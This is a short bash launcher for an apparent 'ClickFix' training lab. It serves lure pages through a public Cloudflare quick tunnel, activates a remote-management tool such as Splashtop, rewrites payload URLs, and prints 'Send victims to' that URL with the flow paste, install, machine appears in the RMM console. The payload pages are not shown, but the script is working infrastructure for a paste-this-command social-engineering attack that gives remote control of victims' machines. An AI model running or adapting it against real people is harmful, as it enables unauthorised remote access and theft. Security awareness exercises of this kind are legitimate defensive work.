#!/bin/bash
set -e
ROOT=/var/www/html/ttx

# 1. prepare served copies; keep the operator's module files unchanged
python3 /opt/ttx/facilitator/prepare.py

# 2. nginx (access log -> docker logs and local dashboard)
nginx &

# Facilitator view listens on a host-local port via docker compose.
python3 /opt/ttx/facilitator/server.py &

# 3. fresh quick tunnel
pkill -f "cloudflared tunnel" 2>/dev/null || true; sleep 1
cloudflared tunnel --url http://localhost:80 > /tmp/cloudflared.log 2>&1 &

# 4. scrape URL with retry (no fixed-sleep race)
URL=""
for i in $(seq 1 15); do
  sleep 2
  URL=$(grep -o 'https://[a-z0-9-]*\.trycloudflare\.com' /tmp/cloudflared.log | head -1)
  [ -n "$URL" ] && break
done
[ -z "$URL" ] && { echo "ERROR: no tunnel URL - see /tmp/cloudflared.log"; exit 1; }

# 5. activate the selected RMM tool (RMM_TOOL comes from .env via compose)
"$ROOT/select-rmm.sh" "${RMM_TOOL:-splashtop}"

# 6. rewrite payload URLs in the served copies
"$ROOT/set-url.sh" "$URL"

TOOL_LINE=$(cat "$ROOT/.active-rmm" 2>/dev/null || echo "unknown")

echo "=================================================="
echo "  TTX CLICKFIX LAB IS LIVE"
echo "  Active RMM:        $TOOL_LINE"
echo "  Send victims to:   $URL/ttx/"
echo "  Watch beacons:     docker logs -f ttx-lab"
echo "  Facilitator view:  http://localhost:3000"
echo "  Victim flow:       paste -> install -> machine"
echo "                     appears in your RMM console"
echo "=================================================="

tail -f /dev/null
